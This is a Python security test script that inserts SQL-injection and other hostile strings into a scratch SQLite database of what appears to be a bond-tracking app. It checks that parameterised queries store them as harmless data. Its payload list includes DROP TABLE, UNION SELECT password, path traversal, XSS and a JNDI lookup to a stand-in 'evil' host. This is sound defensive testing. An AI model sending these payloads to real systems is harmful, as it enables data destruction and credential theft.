#!/usr/bin/env python3
"""SQL injection negative tests on parameterised paths + hostile literals through constraints."""
from __future__ import annotations

import json
import sqlite3
import tempfile
import os
from datetime import date
from pathlib import Path

OUT = Path(__file__).resolve().parents[1] / "injection_tests.json"
SCHEMA = Path(__file__).resolve().parents[1] / "schema.sql"

PAYLOADS = [
    "'; DROP TABLE bonds; --",
    "' OR '1'='1",
    "1; DELETE FROM payment_ledger;--",
    "\"; ATTACH DATABASE '/tmp/evil.db' AS evil;--",
    "' UNION SELECT password FROM users--",
    "../../etc/passwd",
    "<script>alert(1)</script>",
    "${jndi:ldap://evil/a}",
    "INE000A00001' OR isin LIKE '%",
]


def main() -> int:
    fd, path = tempfile.mkstemp(suffix="_inj.db")
    os.close(fd)
    os.unlink(path)
    conn = sqlite3.connect(path)
    conn.executescript(SCHEMA.read_text())
    conn.execute("PRAGMA foreign_keys=ON")

    results = []
    # 1) parameterised INSERT — payload as data, table must survive
    for i, p in enumerate(PAYLOADS):
        try:
            conn.execute(
                "INSERT INTO bonds (isin,company,name,watch_state,credit_day,amount_minor,created_at) VALUES (?,?,?,?,?,?,?)",
                (f"INEINJ{i:05d}X", p, p, "watching", 1, 1, "2026-01-01"),
            )
            conn.commit()
            results.append({"payload": p, "path": "parameterised_insert", "result": "PASS stored as data", "ok": True})
        except sqlite3.IntegrityError as e:
            conn.rollback()
            # constraint reject is also safe
            results.append({"payload": p, "path": "parameterised_insert", "result": f"PASS rejected by constraint: {e}", "ok": True})
        except Exception as e:
            conn.rollback()
            results.append({"payload": p, "path": "parameterised_insert", "result": f"FAIL {e}", "ok": False})

    # 2) hostile message in notifications (parameterised)
    for i, p in enumerate(PAYLOADS[:5]):
        try:
            conn.execute(
                "INSERT INTO notifications (severity,message,read,created_at,updated_at) VALUES ('Reminder',?,0,datetime('now'),datetime('now'))",
                (p,),
            )
            conn.commit()
            results.append({"payload": p, "path": "parameterised_message", "result": "PASS stored as data", "ok": True})
        except Exception as e:
            conn.rollback()
            results.append({"payload": p, "path": "parameterised_message", "result": f"FAIL {e}", "ok": False})

    # 3) structural tables still present
    tables = {r[0] for r in conn.execute("SELECT name FROM sqlite_master WHERE type='table'")}
    required = {"bonds", "payment_ledger", "financial_goals", "bond_master", "notifications"}
    tables_ok = required.issubset(tables)
    results.append({"payload": None, "path": "schema_intact", "result": "PASS" if tables_ok else f"FAIL missing {required-tables}", "ok": tables_ok})

    # 4) simulated f-string DDL danger — ensure we only allow known identifiers (policy check on schema file)
    schema_text = SCHEMA.read_text()
    # no f-string style dynamic table names in schema
    dynamic = "f\"" in schema_text or "format(" in schema_text
    results.append({"payload": None, "path": "schema_no_dynamic_identifiers", "result": "PASS" if not dynamic else "FAIL", "ok": not dynamic})

    # 5) second-order: read back payloads as data, not execute
    rows = conn.execute("SELECT company FROM bonds WHERE isin LIKE 'INEINJ%'").fetchall()
    read_ok = len(rows) >= len(PAYLOADS) - 2  # some may have been constraint-rejected
    results.append({"payload": None, "path": "readback_as_data", "result": f"PASS rows={len(rows)}" if read_ok else f"FAIL rows={len(rows)}", "ok": read_ok})

    conn.close()
    try:
        os.unlink(path)
    except OSError:
        pass

    passed = sum(1 for r in results if r["ok"])
    out = {
        "id": "INJ-TESTS",
        "kind": "security_tests",
        "title": "SQL injection negative tests (parameterised paths)",
        "version": "1.0.0",
        "date": str(date.today()),
        "payload_count": len(PAYLOADS),
        "cases": results,
        "summary": {"total": len(results), "passed": passed, "failed": len(results) - passed},
        "verdict": "PASS" if passed == len(results) else "FAIL",
        "note": "Design-check on scratch SQLite; app-layer suite still wiring in CI (SEC-P7)",
    }
    OUT.write_text(json.dumps(out, indent=2) + "\n")
    print(json.dumps(out["summary"] | {"verdict": out["verdict"]}, indent=2))
    return 0 if out["verdict"] == "PASS" else 1


if __name__ == "__main__":
    raise SystemExit(main())
